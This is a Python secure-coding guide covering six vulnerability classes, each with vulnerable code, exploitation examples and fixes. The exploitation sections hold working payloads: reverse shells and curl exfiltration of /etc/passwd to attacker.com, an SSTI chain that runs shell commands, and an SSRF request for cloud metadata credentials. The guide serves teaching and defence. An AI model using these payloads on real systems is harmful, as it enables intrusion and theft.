# Python Security Vulnerabilities

---

## Case 1: SQL Injection via f-strings

### Vulnerable Code

```python
import sqlite3

def get_user(email: str):
    conn = sqlite3.connect("db.sqlite")
    cursor = conn.cursor()
    cursor.execute(f"SELECT * FROM users WHERE email = '{email}'")
    return cursor.fetchone()
```

### Explanation

Python f-strings perform direct string interpolation, inserting user-controlled values into the SQL statement without escaping. Any SQL metacharacters in `email` become part of the query syntax tree.

### Exploitation

```python
get_user("admin@example.com' UNION SELECT id, password FROM admins--")
```

The query becomes:

```sql
SELECT * FROM users WHERE email = 'admin@example.com' UNION SELECT id, password FROM admins--'
```

Admin password hashes are returned alongside user data.

### Fixed Code

```python
import sqlite3

def get_user(email: str):
    conn = sqlite3.connect("db.sqlite")
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users WHERE email = ?", (email,))
    return cursor.fetchone()
```

The `?` placeholder passes the value as a bound parameter, keeping data and SQL syntax separate. The database driver handles escaping.

---

## Case 2: Command Injection in subprocess

### Vulnerable Code

```python
import subprocess

def ping_host(host: str):
    output = subprocess.check_output(f"ping -c 1 {host}", shell=True)
    return output.decode()
```

### Explanation

`shell=True` passes the command string to `/bin/sh -c`. Shell metacharacters split and extend the command. The input is interpreted as shell script, not as arguments to `ping`.

### Exploitation

```python
ping_host(";cat /etc/passwd")
```

The shell executes:

```bash
/bin/sh -c "ping -c 1 ;cat /etc/passwd"
```

Reverse shell payload:

```python
ping_host(";bash -i >& /dev/tcp/attacker.com/4444 0>&1")
```

### Fixed Code

```python
import subprocess
import shlex

def ping_host(host: str):
    # Validate input
    if not all(c.isalnum() or c in '.-' for c in host):
        raise ValueError("Invalid host")

    output = subprocess.check_output(
        ["ping", "-c", "1", host],
        timeout=5
    )
    return output.decode()
```

Passing a list of arguments with `shell=False` (the default) avoids shell invocation entirely. The command and arguments are passed directly via `execve()`, so shell metacharacters have no effect.

---

## Case 3: Unsafe Deserialization with pickle

### Vulnerable Code

```python
import pickle
from flask import request

@app.route('/deserialize', methods=['POST'])
def deserialize():
    data = pickle.loads(request.data)
    return {"status": "ok"}
```

### Explanation

`pickle.loads()` reconstructs arbitrary Python objects by executing a stack-based bytecode language built into pickle. A crafted pickle payload can execute arbitrary Python code during deserialization via the `__reduce__` method.

### Exploitation

```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/$(cat /etc/passwd)',))

payload = pickle.dumps(Exploit())
print(payload.hex())
```

Sending this hex blob to `/deserialize` causes the server to execute `os.system()`, exfiltrating `/etc/passwd` to the attacker's host.

### Fixed Code

```python
import json
from flask import request

@app.route('/deserialize', methods=['POST'])
def deserialize():
    data = json.loads(request.data)
    return {"status": "ok"}
```

**If pickle is absolutely required — use a restricted unpickler:**

```python
import pickle
import io

class RestrictedUnpickler(pickle.Unpickler):
    ALLOWED_CLASSES = {'User', 'Address', 'Order'}

    def find_class(self, module, name):
        if name not in self.ALLOWED_CLASSES:
            raise pickle.UnpicklingError(f"Class {name} not allowed")
        return super().find_class(module, name)

def safe_loads(data):
    return RestrictedUnpickler(io.BytesIO(data)).load()
```

---

## Case 4: SSTI in Jinja2/Flask

### Vulnerable Code

```python
from flask import request, render_template_string

@app.route('/greet')
def greet():
    name = request.args.get('name', 'World')
    return render_template_string(f"Hello {name}")
```

### Explanation

`render_template_string()` compiles and renders a Jinja2 template. When user input is concatenated into the template string itself (not passed as context), it is interpreted as template syntax. Jinja2's `{{ }}`, `{% %}`, and `{# #}` delimiters can access Python objects through the template engine.

### Exploitation

```
GET /greet?name={{config}}
```

Returns the Flask application configuration, including `SECRET_KEY` and database URIs.

```
GET /greet?name={{''.__class__.__mro__[1].__subclasses__()}}
```

Lists all subclasses of `object`, used to find a class with access to `os` or `subprocess`.

```
GET /greet?name={{''.__class__.__mro__[1].__subclasses__()[X].__init__.__globals__['os'].popen('id').read()}}
```

Where `X` is the index of a class (e.g., `Popen`, `_Iterable`) that provides access to the `os` module. This executes arbitrary shell commands.

### Fixed Code

```python
from flask import request, render_template_string

@app.route('/greet')
def greet():
    name = request.args.get('name', 'World')
    # Pass as context variable — not part of template string
    return render_template_string("Hello {{ name }}", name=name)
```

User input is passed as template context, not embedded in the template string. The `{{ name }}` placeholder renders the value as a plain string, never as template instructions. Jinja2's autoescaping further mitigates XSS.

---

## Case 5: SSRF with requests

### Vulnerable Code

```python
import requests
from flask import request

@app.route('/fetch')
def fetch_url():
    url = request.form['url']
    resp = requests.get(url, timeout=10)
    return resp.text
```

### Explanation

`requests.get()` fetches any URL without restrictions. Internal services, cloud metadata endpoints, and container orchestration APIs become accessible through the vulnerable endpoint.

### Exploitation

```python
POST /fetch
Content-Type: application/x-www-form-urlencoded

url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin
```

AWS IAM credentials are returned. The same technique works against GCP (`metadata.google.internal`), Azure, Kubernetes API, and internal databases.

### Fixed Code

```python
import requests
import ipaddress
import re
from urllib.parse import urlparse
from flask import request

ALLOWED_HOSTS = {'api.example.com', 'cdn.example.com'}
ALLOWED_SCHEMES = {'https'}

def is_private_ip(hostname: str) -> bool:
    try:
        addr = ipaddress.ip_address(hostname)
        return addr.is_private or addr.is_loopback or addr.is_link_local
    except ValueError:
        return False

@app.route('/fetch')
def fetch_url():
    url = request.form['url']
    parsed = urlparse(url)

    # Protocol check
    if parsed.scheme not in ALLOWED_SCHEMES:
        return "Only HTTPS allowed", 400

    # Host allowlist check
    if parsed.hostname not in ALLOWED_HOSTS:
        return "Host not allowed", 400

    # Private IP check
    if is_private_ip(parsed.hostname):
        return "Private IP not allowed", 400

    # DNS resolution check
    import socket
    try:
        addrs = socket.getaddrinfo(parsed.hostname, 443)
        for family, type, proto, canonname, sockaddr in addrs:
            if is_private_ip(sockaddr[0]):
                return "Resolved to private IP", 400
    except socket.gaierror:
        return "DNS resolution failed", 400

    resp = requests.get(url, timeout=10)
    return resp.text
```

---

## Case 6: YAML Deserialization

### Vulnerable Code

```python
import yaml
from flask import request

@app.route('/load-config', methods=['POST'])
def load_config():
    config = yaml.load(request.data)
    return {"status": "ok"}
```

### Explanation

`yaml.load()` without a `Loader` parameter (or with `FullLoader`) deserializes arbitrary YAML tags. PyYAML's tag system can instantiate arbitrary Python classes, call functions, and execute shell commands through `!!python/object:`, `!!python/module:`, and `!!python/name:` tags.

### Exploitation

```yaml
!!python/object/apply:os.system ["curl http://attacker.com/$(cat /etc/passwd)"]
```

When `yaml.load()` processes this, it calls `os.system()` with the payload, exfiltrating the password file.

```yaml
!!python/object:subprocess.Popen
args: [bash, -c, 'bash -i >& /dev/tcp/attacker.com/4444 0>&1']
```

This spawns a reverse shell.

### Fixed Code

```python
import yaml
from flask import request

@app.route('/load-config', methods=['POST'])
def load_config():
    config = yaml.safe_load(request.data)
    return {"status": "ok"}
```

`yaml.safe_load()` only parses safe YAML types (dicts, lists, strings, numbers, booleans, None). Arbitrary Python object creation and function calls are blocked. For most configuration use cases, this is sufficient.
